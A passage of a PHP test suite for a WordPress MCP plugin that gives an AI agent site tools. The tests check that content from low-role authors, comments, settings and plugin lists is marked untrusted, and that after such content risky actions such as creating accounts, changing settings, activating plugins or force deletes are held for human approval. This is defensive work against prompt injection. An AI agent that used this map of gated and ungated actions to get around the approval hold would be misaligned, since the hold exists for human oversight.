	eq( BT_MCP_Registry::untrusted_sources_for( 'wp_list_posts', array(), array( 'posts' => array( array( 'id' => 301, 'author' => 1 ), array( 'id' => 302, 'author' => 2 ) ) ) ), array(), 'list of site-team posts is trusted' );
	$user = run( 'wp_get_user', array( 'id' => 2 ) );
	ok( ! isset( $user['untrusted'] ), 'editor account read carries no envelope' );
	$meta = run( 'wp_get_user_meta', array( 'id' => 2 ) );
	ok( ! isset( $meta['untrusted'] ), 'editor user meta carries no envelope' );
	smart_add_term( 60, 'post_tag', 'qa-team', 1 );
	$tags = run( 'wp_list_tags', array( 'per_page' => 50 ) );
	noerr( $tags, 'tag list read' );
	ok( ! isset( $tags['untrusted'] ), 'terms (Editor/Admin capability) are trusted' );
	eq( BT_MCP_Registry::untrusted_taint(), array(), 'site-team reads do not taint' );
	eq( BT_MCP_Registry::untrusted_sources_for( 'wp_get_menu', array( 'menu_id' => 1 ), array( 'id' => 1, 'name' => 'Main' ) ), array(), 'menus are trusted' );
	eq( BT_MCP_Registry::untrusted_sources_for( 'wp_get_template', array( 'id' => 'x' ), array( 'id' => 'x', 'content' => 'x' ) ), array(), 'templates are trusted' );
	eq( BT_MCP_Registry::untrusted_sources_for( 'wp_get_seo_meta', array( 'post_id' => 301 ), array( 'post_id' => 301, 'description' => 'x' ) ), array(), 'SEO meta of an admin post is trusted' );
	eq( BT_MCP_Registry::untrusted_sources_for( 'wp_get_post_meta', array( 'post_id' => 302 ), array( 'post_id' => 302, 'meta' => array() ) ), array(), 'post meta of an editor post is trusted' );

	// Low-role and unknown authors are outside.
	bt_mcp_test_add_post( 303, array( 'post_author' => 3, 'post_type' => 'post' ) );
	bt_mcp_test_add_post( 304, array( 'post_author' => 0, 'post_type' => 'post' ) );
	ok( BT_MCP_Registry::post_is_outside( 303 ), 'low-role post is outside' );
	ok( BT_MCP_Registry::post_is_outside( 304 ), 'post with no account is outside' );
	eq( BT_MCP_Registry::untrusted_sources_for( 'wp_get_post', array( 'id' => 303 ), array( 'id' => 303, 'title' => 'x' ) ), array( 'post_content' ), 'low-role post read is outside' );
	eq( BT_MCP_Registry::untrusted_sources_for( 'wp_list_posts', array(), array( 'posts' => array( array( 'id' => 301 ), array( 'id' => 303 ) ) ) ), array( 'post_content' ), 'a list that includes a low-role post is outside' );

	// Author checks hold after an edit: admin post last edited by a low-role user.
	bt_mcp_test_add_post( 305, array( 'post_author' => 1, 'post_type' => 'post' ) );
	$GLOBALS['post_meta'][305]['_edit_last'] = array( '3' );
	ok( BT_MCP_Registry::post_is_outside( 305 ), 'admin post last edited by a low-role user is outside' );
	$GLOBALS['post_meta'][305]['_edit_last'] = array( '2' );
	ok( ! BT_MCP_Registry::post_is_outside( 305 ), 'post last edited by an Editor is trusted again' );

	// Low-role user bio and meta are outside end to end.
	$low = run( 'wp_get_user', array( 'id' => 3 ) );
	noerr( $low, 'low-role account read runs' );
	ok( isset( $low['untrusted'] ) && is_array( $low['untrusted'] ), 'low-role account carries an envelope' );
	eq( $low['untrusted']['sources'], array( 'user_bio' ), 'low-role account envelope names user_bio' );
	eq( BT_MCP_Registry::untrusted_taint()['sources'], array( 'user_bio' ), 'low-role account taints the caller' );
	BT_MCP_Registry::clear_untrusted_taint();

	// Anonymous comment text is always outside.
	eq( BT_MCP_Registry::untrusted_sources_for( 'wp_list_comments', array( 'post_id' => 301 ), array( 'comments' => array( array( 'content' => 'x' ) ) ) ), array( 'comment_content' ), 'comment text is outside regardless of author' );
	eq( BT_MCP_Registry::untrusted_sources_for( 'wp_list_comments', array( 'post_id' => 301 ), array( 'comments' => array() ) ), array(), 'an empty comment list is not tainted' );

	// Low-role user meta/bios are outside; the proven reader gaps are closed.
	$um = run( 'wp_get_user_meta', array( 'id' => 3 ) );
	ok( isset( $um['untrusted'] ), 'low-role user meta carries an envelope' );
	BT_MCP_Registry::clear_untrusted_taint();
	eq( BT_MCP_Registry::untrusted_sources_for( 'wp_get_seo_meta', array( 'post_id' => 303 ), array( 'post_id' => 303 ) ), array( 'post_content' ), 'SEO meta of a low-role post is outside' );
	eq( BT_MCP_Registry::untrusted_sources_for( 'wp_get_post_meta', array( 'post_id' => 303 ), array( 'post_id' => 303, 'meta' => array() ) ), array( 'post_content' ), 'meta of a low-role post is outside' );
	eq( BT_MCP_Registry::untrusted_sources_for( 'wp_get_author_social', array( 'user_id' => 3 ), array( 'user_id' => 3 ) ), array( 'author_social' ), 'low-role author social is outside' );
	eq( BT_MCP_Registry::untrusted_sources_for( 'wp_get_term_meta', array( 'term_id' => 60 ), array( 'term_id' => 60, 'meta' => array() ) ), array( 'term_meta' ), 'term meta has no determinable author: outside' );
	eq( BT_MCP_Registry::untrusted_sources_for( 'wp_get_site_settings', array(), array( 'settings' => array() ) ), array( 'site_settings' ), 'site settings author undetermined: outside' );
	eq( BT_MCP_Registry::untrusted_sources_for( 'wp_get_theme_mods', array(), array( 'mods' => array() ) ), array( 'theme_mods' ), 'theme mods outside' );
	eq( BT_MCP_Registry::untrusted_sources_for( 'wp_get_rankmath_globals', array(), array( 'values' => array() ) ), array( 'seo_settings' ), 'rank math globals outside' );
	eq( BT_MCP_Registry::untrusted_sources_for( 'wp_get_undo', array( 'id' => 1 ), array( 'id' => 1, 'state' => array() ) ), array( 'undo_content' ), 'undo before-state outside' );
	eq( BT_MCP_Registry::untrusted_sources_for( 'wp_list_plugins', array(), array( 'plugins' => array() ) ), array( 'plugin_metadata' ), 'plugin list outside' );

	// After outside content, only risky actions wait; ordinary content edits run.
	BT_MCP_Registry::clear_untrusted_taint();
	$low = run( 'wp_get_user', array( 'id' => 3 ) );
	ok( isset( $low['untrusted'] ), 're-taint for risky-action checks' );
	$edit_info = BT_MCP_Registry::get_tool_info( array( 'name' => 'wp_update_post', 'arguments' => array( 'id' => 301, 'title' => 'Typo fixed' ) ) );
	ok( empty( $edit_info['gating']['would_park'] ), 'an ordinary undoable content edit reports run after outside content' );
	ok( ! empty( BT_MCP_Registry::untrusted_taint() ), 'the content edit check left the taint in place' );
	$before = count( $GLOBALS['users'] );
	$held   = run( 'wp_create_user', array( 'username' => 'qa-by-author', 'email' => 'qa-by-author@example.test', 'password' => 'Qa-By-1!', 'role' => 'subscriber' ) );
	code( $held, 'bt_mcp_approval_pending', 'accounts are held after outside content' );
	eq( is_wp_error( $held ) ? $held->get_error_data()['rule'] : '', 'T1', 'held under T1' );
	eq( count( $GLOBALS['users'] ), $before, 'held account write created no user' );
	$held2 = run( 'wp_create_user', array( 'username' => 'qa-yes', 'email' => 'qa-yes@example.test', 'password' => 'Qa-By-2!', 'role' => 'subscriber', 'untrusted_ack' => true ) );
	code( $held2, 'bt_mcp_approval_pending', 'untrusted_ack true still held' );
	$settings = run( 'wp_update_site_settings', array( 'blogdescription' => 'Changed after outside' ) );
	code( $settings, 'bt_mcp_approval_pending', 'settings are held after outside content' );
	$plugin = run( 'wp_activate_plugin', array( 'plugin' => 'hello-dolly/hello.php' ) );
	code( $plugin, 'bt_mcp_approval_pending', 'plugins are held after outside content' );
	$perm = run( 'wp_delete_category', array( 'category_id' => 60 ) );
	code( $perm, 'bt_mcp_approval_pending', 'permanent deletes are held after outside content' );

	// The risky-action table itself.
	ok( BT_MCP_Capabilities::needs_untrusted_ack( 'wp_update_post', array( 'id' => 1 ) ) === false, 'content edit is not risky' );
	ok( BT_MCP_Capabilities::needs_untrusted_ack( 'wp_delete_post', array( 'id' => 1 ) ) === false, 'trash delete is not risky' );
	ok( BT_MCP_Capabilities::needs_untrusted_ack( 'wp_delete_post', array( 'id' => 1, 'force' => true ) ) === true, 'force delete is risky' );
	ok( BT_MCP_Capabilities::needs_untrusted_ack( 'wp_delete_page', array( 'id' => 1, 'force' => true ) ) === true, 'force page delete is risky' );
	ok( BT_MCP_Capabilities::needs_untrusted_ack( 'wp_update_user', array( 'id' => 2, 'first_name' => 'x' ) ) === true, 'account change is risky' );
	ok( BT_MCP_Capabilities::needs_untrusted_ack( 'wp_update_site_settings', array( 'blogdescription' => 'x' ) ) === true, 'settings change is risky' );
	ok( BT_MCP_Capabilities::needs_untrusted_ack( 'wp_activate_plugin', array( 'plugin' => 'akismet/akismet.php' ) ) === true, 'plugin change is risky' );

	// New switch defaults off.
	eq( BT_MCP_Mail_File_Switches::is_on( 'run_php_js' ), false, 'run_php_js switch defaults off' );
	ok( in_array( 'run_php_js', BT_MCP_Mail_File_Switches::keys(), true ), 'run_php_js is a switch key' );
}

/**
 * wp_list_media follows its media rows' author and last editor, so Admin and
 * Editor media stays trusted while a low-role upload still taints.
 */
function test_media_list_taint_by_author() {
	smart_reset();
	bt_mcp_test_add_post( 320, array( 'post_author' => 1, 'post_type' => 'attachment' ) );
	bt_mcp_test_add_post( 321, array( 'post_author' => 2, 'post_type' => 'attachment' ) );
	bt_mcp_test_add_post( 322, array( 'post_author' => 3, 'post_type' => 'attachment' ) );
	eq( BT_MCP_Registry::untrusted_sources_for( 'wp_get_media', array( 'id' => 320 ), array( 'id' => 320, 'author' => 1 ) ), array(), 'wp_get_media of Admin media is trusted' );
	eq( BT_MCP_Registry::untrusted_sources_for( 'wp_list_media', array(), array( 'media' => array( array( 'id' => 320, 'author' => 1 ) ) ) ), array(), 'wp_list_media over Admin media is trusted' );
	eq( BT_MCP_Registry::untrusted_sources_for( 'wp_list_media', array(), array( 'media' => array( array( 'id' => 321, 'author' => 2 ) ) ) ), array(), 'wp_list_media over Editor media is trusted' );
	eq( BT_MCP_Registry::untrusted_sources_for( 'wp_list_media', array(), array( 'media' => array( array( 'id' => 322, 'author' => 3 ) ) ) ), array( 'media_caption' ), 'wp_list_media over low-role media is outside' );
	eq( BT_MCP_Registry::untrusted_sources_for( 'wp_list_media', array(), array( 'media' => array( array( 'id' => 320, 'author' => 1 ), array( 'id' => 322, 'author' => 3 ) ) ) ), array( 'media_caption' ), 'wp_list_media mixing Admin and low-role media is outside' );
}
